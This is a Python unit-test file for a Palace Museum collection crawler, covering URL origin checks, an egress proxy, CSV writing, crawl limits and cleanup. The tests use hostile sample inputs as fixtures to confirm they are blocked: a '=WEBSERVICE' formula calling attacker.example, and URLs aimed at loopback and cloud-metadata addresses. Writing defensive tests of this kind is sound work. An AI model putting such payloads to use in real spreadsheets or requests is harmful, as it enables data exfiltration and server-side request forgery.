import csv
import os
from pathlib import Path
import subprocess
import sys
import tempfile
import unittest
from unittest.mock import Mock, patch

from bs4 import BeautifulSoup

from palace_museum_crawler import (
    artifact_data_manager,
    artifact_details_crawler,
    csv_writer,
    url_policy,
)
from palace_museum_crawler import cli as crawler_cli
from palace_museum_crawler.artifact_types import class_mapping, type_mapping
from palace_museum_crawler.errors import IncompleteCrawlError


class UrlPolicyTests(unittest.TestCase):
    def test_accepts_intended_relative_and_absolute_urls(self):
        self.assertEqual(
            url_policy.resolve_palace_url('/collection/ceramics/123.html'),
            'https://www.dpm.org.cn/collection/ceramics/123.html',
        )
        self.assertEqual(
            url_policy.resolve_palace_url(
                'https://www.dpm.org.cn:443/explore/ceramics.html?page=2'
            ),
            'https://www.dpm.org.cn/explore/ceramics.html?page=2',
        )

    def test_rejects_urls_outside_the_crawler_origin(self):
        unsafe_urls = (
            'http://www.dpm.org.cn/explore/ceramics.html',
            'https://user@www.dpm.org.cn/explore/ceramics.html',
            'https://www.dpm.org.cn:444/explore/ceramics.html',
            'https://www.dpm.org.cn.evil.example/explore/ceramics.html',
            'https://127.0.0.1/collection/ceramics/123.html',
            '//169.254.169.254/ancient/books/123.html',
            'https://www.dpm.org.cn\\@127.0.0.1/collection/ceramics/123.html',
            ' https://www.dpm.org.cn/explore/ceramics.html',
            'https://www.dpm.org.cn/explore/%2e%2e/private/status',
            'https://www.dpm.org.cn/private/status',
        )

        for unsafe_url in unsafe_urls:
            with self.subTest(url=unsafe_url):
                with self.assertRaisesRegex(ValueError, 'Unsafe Palace Museum URL'):
                    url_policy.resolve_palace_url(unsafe_url)

    def test_proxy_allows_only_the_exact_https_origin(self):
        self.assertTrue(
            url_policy._is_allowed_connect_target('www.dpm.org.cn:443')
        )
        for target in (
            'www.dpm.org.cn:80',
            'www.dpm.org.cn.evil.example:443',
            '127.0.0.1:443',
            'user@www.dpm.org.cn:443',
        ):
            with self.subTest(target=target):
                self.assertFalse(url_policy._is_allowed_connect_target(target))

    def test_redirect_destination_is_revalidated(self):
        class RedirectingDriver:
            current_url = None

            def get(self, _url):
                self.current_url = 'https://127.0.0.1/collection/ceramics/123.html'

        with self.assertRaisesRegex(ValueError, 'Unsafe Palace Museum URL'):
            url_policy.navigate_to_palace_url(
                RedirectingDriver(), '/collection/ceramics/123.html'
            )

    def test_proxy_discards_non_public_dns_answers(self):
        address_results = [
            (2, 1, 6, '', ('127.0.0.1', 443)),
            (2, 1, 6, '', ('224.0.0.1', 443)),
            (2, 1, 6, '', ('93.184.216.34', 443)),
        ]
        with patch.object(url_policy.socket, 'getaddrinfo', return_value=address_results):
            endpoints = url_policy._public_palace_endpoints()

        self.assertEqual(
            endpoints,
            [(2, 1, 6, ('93.184.216.34', 443))],
        )

    def test_chrome_proxy_cannot_bypass_loopback(self):
        class FakeOptions:
            def __init__(self):
                self.arguments = []

            def add_argument(self, argument):
                self.arguments.append(argument)

        proxy = url_policy.PalaceMuseumEgressProxy()
        proxy._server = type('Server', (), {'server_address': ('127.0.0.1', 3210)})()
        options = FakeOptions()

        proxy.configure_chrome(options)

        self.assertIn('--proxy-server=http://127.0.0.1:3210', options.arguments)
        self.assertIn('--proxy-bypass-list=<-loopback>', options.arguments)
        self.assertIn('--host-resolver-rules=MAP * ~NOTFOUND', options.arguments)
        self.assertIn('--disable-quic', options.arguments)


class CsvWriterTests(unittest.TestCase):
    def test_appends_rows_and_writes_header_once(self):
        with tempfile.TemporaryDirectory() as temp_dir:
            first = class_mapping['ceramics']()
            first.update_info('文物名称', '器物一')
            second = class_mapping['ceramics']()
            second.update_info('文物名称', '器物二')

            output_path = csv_writer.append_artifact(temp_dir, first)
            csv_writer.append_artifact(temp_dir, second)

            with output_path.open(newline='', encoding='utf-8') as output_file:
                rows = list(csv.reader(output_file))

        self.assertEqual(rows[0], list(class_mapping['ceramics']().info))
        self.assertEqual([row[0] for row in rows[1:]], ['器物一', '器物二'])

    def test_neutralizes_formula_prefixes_after_leading_whitespace(self):
        unsafe_values = [
            '=WEBSERVICE("https://attacker.example")',
            '+SUM(1,1)',
            '-2+3',
            '@SUM(1,1)',
            '\t=FORMULA()',
            '\r=FORMULA()',
            '\n=FORMULA()',
            ' \u00a0=FORMULA()',
            '\u2003@FORMULA()',
        ]

        with tempfile.TemporaryDirectory() as temp_dir:
            for value in unsafe_values:
                artifact = class_mapping['ceramics']()
                artifact.update_info('文物名称', value)
                output_path = csv_writer.append_artifact(temp_dir, artifact)

            with output_path.open(newline='', encoding='utf-8') as output_file:
                rows = list(csv.reader(output_file))

        self.assertEqual(
            [row[0] for row in rows[1:]],
            ["'" + value for value in unsafe_values],
        )

    def test_preserves_non_formula_cell_values(self):
        safe_values = ['', '器物一', '  清代', 'https://images.example/item.jpg']

        with tempfile.TemporaryDirectory() as temp_dir:
            for value in safe_values:
                artifact = class_mapping['ceramics']()
                artifact.update_info('文物名称', value)
                output_path = csv_writer.append_artifact(temp_dir, artifact)

            with output_path.open(newline='', encoding='utf-8') as output_file:
                rows = list(csv.reader(output_file))

        self.assertEqual([row[0] for row in rows[1:]], safe_values)

    def test_rejects_artifacts_without_a_category(self):
        with tempfile.TemporaryDirectory() as temp_dir:
            with self.assertRaisesRegex(ValueError, 'Unsupported artifact type'):
                csv_writer.append_artifact(temp_dir, object())

    def test_output_limit_rejects_row_without_growing_file(self):
        with tempfile.TemporaryDirectory() as temp_dir:
            first = class_mapping['ceramics']()
            first.update_info('文物名称', '器物一')
            output_path = csv_writer.append_artifact(temp_dir, first)
            original_output = output_path.read_bytes()

            second = class_mapping['ceramics']()
            second.update_info('文物名称', '器物二')
            with self.assertRaisesRegex(IncompleteCrawlError, 'output byte limit'):
                csv_writer.append_artifact(
                    temp_dir,
                    second,
                    max_output_bytes=len(original_output),
                )

            self.assertEqual(output_path.read_bytes(), original_output)


class ArtifactProcessingTests(unittest.TestCase):
    @staticmethod
    def limits(**overrides):
        values = {
            'max_pages': 10,
            'max_artifacts': 10,
            'max_requests': 10,
            'max_elapsed_seconds': 10,
            'max_output_bytes': 10_000,
        }
        values.update(overrides)
        return artifact_details_crawler.CrawlLimits(**values)

    def test_detail_row_is_parsed_and_written_to_csv(self):
        row = BeautifulSoup(
            '<tr><td>器物</td><td>清</td><td>分类</td><td>窑口</td>'
            '<td><img src="/Uploads/Picture/test.jpg"></td></tr>',
            'html.parser',
        ).tr
        driver = type('Driver', (), {
            'page_source': '<div class="content_edit"><p>测试简介</p></div>'
        })()
        old_driver = artifact_details_crawler.global_driver
        old_counts = (
            artifact_details_crawler.artifact_total_num,
            artifact_details_crawler.artifact_num,
            artifact_details_crawler.ancient_num,
        )
        artifact_details_crawler.set_global_driver(driver)
        artifact_details_crawler.current_artifact_type = 'ceramics'
        artifact_details_crawler.ancient_text = None
        artifact_details_crawler.artifact_total_num = 0
        artifact_details_crawler.artifact_num = 0
        artifact_details_crawler.ancient_num = 0
        append_artifact = csv_writer.append_artifact

        try:
            with tempfile.TemporaryDirectory() as temp_dir:
                with patch.object(
                    artifact_details_crawler.csv_writer,
                    'append_artifact',
                    side_effect=lambda folder, item: append_artifact(
                        Path(temp_dir) / folder, item
                    ),
                ):
                    artifact_details_crawler.process_artifact_details(row, 1, 1)

                output_path = Path(temp_dir) / 'crawled_csv' / 'ceramics.csv'
                with output_path.open(newline='', encoding='utf-8') as output_file:
                    rows = list(csv.reader(output_file))

            self.assertEqual(rows[1][0:2], ['器物', '清'])
            self.assertEqual(
                rows[1][2], 'https://www.dpm.org.cn/Uploads/Picture/test.jpg'
            )
            self.assertEqual(rows[1][-1], '测试简介')
        finally:
            artifact_details_crawler.set_global_driver(old_driver)
            (
                artifact_details_crawler.artifact_total_num,
                artifact_details_crawler.artifact_num,
                artifact_details_crawler.ancient_num,
            ) = old_counts

    def test_absolute_image_urls_are_preserved(self):
        row = BeautifulSoup(
            '<tr><td>器物</td><td>明</td><td>分类</td><td>窑口</td>'
            '<td><img src="https://images.example/item.jpg"></td></tr>',
            'html.parser',
        ).tr

        artifact = artifact_data_manager.extract_table_info(
            row, 'ceramics', '简介', 1, 1, 1, 1
        )

        self.assertEqual(artifact.info['图片链接'], 'https://images.example/item.jpg')

    def test_category_mappings_are_complete_and_consistent(self):
        self.assertEqual(set(class_mapping), set(type_mapping))

    def test_missing_page_number_is_reported(self):
        old_driver = artifact_details_crawler.global_driver
        artifact_details_crawler.set_global_driver(
            type('Driver', (), {'page_source': '<html></html>'})()
        )
        try:
            with self.assertRaisesRegex(ValueError, 'current page number'):
                artifact_details_crawler.extract_page_number()
        finally:
            artifact_details_crawler.set_global_driver(old_driver)

    def test_next_page_returns_false_when_no_next_link_exists(self):
        old_driver = artifact_details_crawler.global_driver
        artifact_details_crawler.set_global_driver(
            type('Driver', (), {'find_elements': lambda *_args: []})()
        )
        try:
            self.assertFalse(artifact_details_crawler.click_next_page())
        finally:
            artifact_details_crawler.set_global_driver(old_driver)

    def test_listing_cycle_is_rejected_before_reprocessing(self):
        budget = artifact_details_crawler.CrawlBudget(
            self.limits(), clock=lambda: 0
        )
        first_page = ('https://example.test/ceramics', '1', ('artifact-1',))
        second_page = ('https://example.test/ceramics', '2', ('artifact-2',))

        budget.start_page(first_page)
        budget.start_page(second_page)
        with self.assertRaisesRegex(IncompleteCrawlError, 'already processed'):
            budget.start_page(first_page)

        self.assertEqual(budget.pages, 2)

    def test_non_progressing_next_link_is_rejected(self):
        page_source = (
            '<a class="now">1</a><div class="wrap parentsHtml">'
            '<div class="table1"><a href="/collection/ceramics/1">item</a>'
            '</div></div>'
        )
        next_button = Mock()
        next_button.get_attribute.side_effect = lambda attribute: {
            'aria-disabled': 'false',
            'class': 'next',
            'href': 'https://www.dpm.org.cn/explore/ceramics.html?page=1',
        }.get(attribute)
        driver = type('Driver', (), {
            'current_url': 'https://www.dpm.org.cn/explore/ceramics.html?page=1',
            'find_elements': lambda *_args: [next_button],
            'page_source': page_source,
        })()
        wait = Mock()
        wait.until.side_effect = [next_button, artifact_details_crawler.TimeoutException()]
        budget = artifact_details_crawler.CrawlBudget(
            self.limits(), clock=lambda: 0
        )
        old_driver = artifact_details_crawler.global_driver
        artifact_details_crawler.set_global_driver(driver)

        try:
            with (
                patch(
                    'palace_museum_crawler.artifact_details_crawler.WebDriverWait',
                    return_value=wait,
                ),
                self.assertRaisesRegex(IncompleteCrawlError, 'did not change'),
            ):
                artifact_details_crawler.click_next_page(budget)

            self.assertEqual(budget.requests, 1)
            next_button.click.assert_called_once_with()
        finally:
            artifact_details_crawler.set_global_driver(old_driver)

    def test_distinct_listing_pages_remain_allowed(self):
        budget = artifact_details_crawler.CrawlBudget(
            self.limits(), clock=lambda: 0
        )

        budget.start_page(('https://example.test/ceramics', '1', ('artifact-1',)))
        budget.start_page(('https://example.test/ceramics', '2', ('artifact-2',)))

        self.assertEqual(budget.pages, 2)

    def test_work_limits_stop_before_excess_work(self):
        limits = self.limits(max_pages=1, max_artifacts=1, max_requests=1)

        page_budget = artifact_details_crawler.CrawlBudget(limits, clock=lambda: 0)
        page_budget.start_page(('category', '1', ('artifact-1',)))
        with self.assertRaisesRegex(IncompleteCrawlError, 'page limit'):
            page_budget.start_page(('category', '2', ('artifact-2',)))

        artifact_budget = artifact_details_crawler.CrawlBudget(
            limits, clock=lambda: 0
        )
        artifact_budget.consume_artifact()
        with self.assertRaisesRegex(IncompleteCrawlError, 'artifact limit'):
            artifact_budget.consume_artifact()

        request_budget = artifact_details_crawler.CrawlBudget(
            limits, clock=lambda: 0
        )
        request_budget.consume_request()
        with self.assertRaisesRegex(IncompleteCrawlError, 'request limit'):
            request_budget.consume_request()

    def test_elapsed_limit_stops_further_work(self):
        clock_values = iter((0, 11))
        budget = artifact_details_crawler.CrawlBudget(
            self.limits(max_elapsed_seconds=10),
            clock=lambda: next(clock_values),
        )

        with self.assertRaisesRegex(IncompleteCrawlError, 'elapsed time limit'):
            budget.consume_request()

    def test_detail_tab_is_closed_when_page_load_fails(self):
        class FakeSwitchTo:
            def __init__(self, driver):
                self.driver = driver

            def window(self, handle):
                self.driver.current_window_handle = handle

        class FakeDriver:
            def __init__(self):
                self.current_window_handle = 'listing'
                self.window_handles = ['listing']
                self.switch_to = FakeSwitchTo(self)
                self.close_count = 0
                self.requested_url = None

            def execute_script(self, _script):
                self.window_handles.append('detail')

            def get(self, url):
                self.requested_url = url
                raise RuntimeError('simulated detail-page failure')

            def close(self):
                self.close_count += 1
                self.window_handles.pop()

        driver = FakeDriver()
        old_driver = artifact_details_crawler.global_driver
        artifact_details_crawler.set_global_driver(driver)
        row = BeautifulSoup(
            '<tr><td><a href="/collection/ceramics/123">详情</a></td></tr>',
            'html.parser',
        ).tr
        try:
            with (
                patch('palace_museum_crawler.artifact_details_crawler.time.sleep'),
                self.assertRaisesRegex(RuntimeError, 'simulated detail-page failure'),
            ):
                artifact_details_crawler.process_artifact_row(row, 1, 1)

            self.assertEqual(driver.current_window_handle, 'listing')
            self.assertEqual(driver.close_count, 1)
            self.assertEqual(driver.window_handles, ['listing'])
            self.assertEqual(
                driver.requested_url,
                'https://www.dpm.org.cn/collection/ceramics/123',
            )
        finally:
            artifact_details_crawler.set_global_driver(old_driver)

    def test_foreign_detail_url_is_rejected_before_navigation(self):
        class FakeDriver:
            def __init__(self):
                self.current_window_handle = 'listing'
                self.window_handles = ['listing']
                self.navigation_count = 0

            def execute_script(self, _script):
                self.navigation_count += 1

            def get(self, _url):
                self.navigation_count += 1

        driver = FakeDriver()
        old_driver = artifact_details_crawler.global_driver
        artifact_details_crawler.set_global_driver(driver)
        row = BeautifulSoup(
            '<tr><td><a href="https://127.0.0.1/collection/ceramics/123">'
            '详情</a></td></tr>',
            'html.parser',
        ).tr
        try:
            with self.assertRaisesRegex(ValueError, 'Unsafe Palace Museum URL'):
                artifact_details_crawler.process_artifact_row(row, 1, 1)

            self.assertEqual(driver.navigation_count, 0)
            self.assertEqual(driver.window_handles, ['listing'])
        finally:
            artifact_details_crawler.set_global_driver(old_driver)


class EntryPointTests(unittest.TestCase):
    def test_import_does_not_start_browser_or_create_runtime_files(self):
        project_root = Path(__file__).resolve().parents[1]
        environment = os.environ.copy()
        environment['PYTHONPATH'] = str(project_root)

        with tempfile.TemporaryDirectory() as temp_dir:
            subprocess.run(
                [
                    sys.executable,
                    '-c',
                    'import palace_museum_crawler; import process_crawler',
                ],
                cwd=temp_dir,
                env=environment,
                check=True,
                capture_output=True,
                text=True,
            )
            self.assertEqual(list(Path(temp_dir).iterdir()), [])

    def test_browser_is_closed_when_startup_fails(self):
        class FakeDriver:
            quit_called = False

            def get(self, _url):
                raise RuntimeError('simulated startup failure')

            def quit(self):
                self.quit_called = True

        driver = FakeDriver()
        with (
            patch('palace_museum_crawler.cli.logging.basicConfig'),
            patch('palace_museum_crawler.cli.webdriver.Chrome', return_value=driver),
            patch(
                'palace_museum_crawler.cli.artifact_details_crawler.set_global_driver'
            ),
            patch('palace_museum_crawler.cli.time.sleep'),
            self.assertRaisesRegex(RuntimeError, 'simulated startup failure'),
        ):
            crawler_cli.main()

        self.assertTrue(driver.quit_called)


if __name__ == '__main__':
    unittest.main()
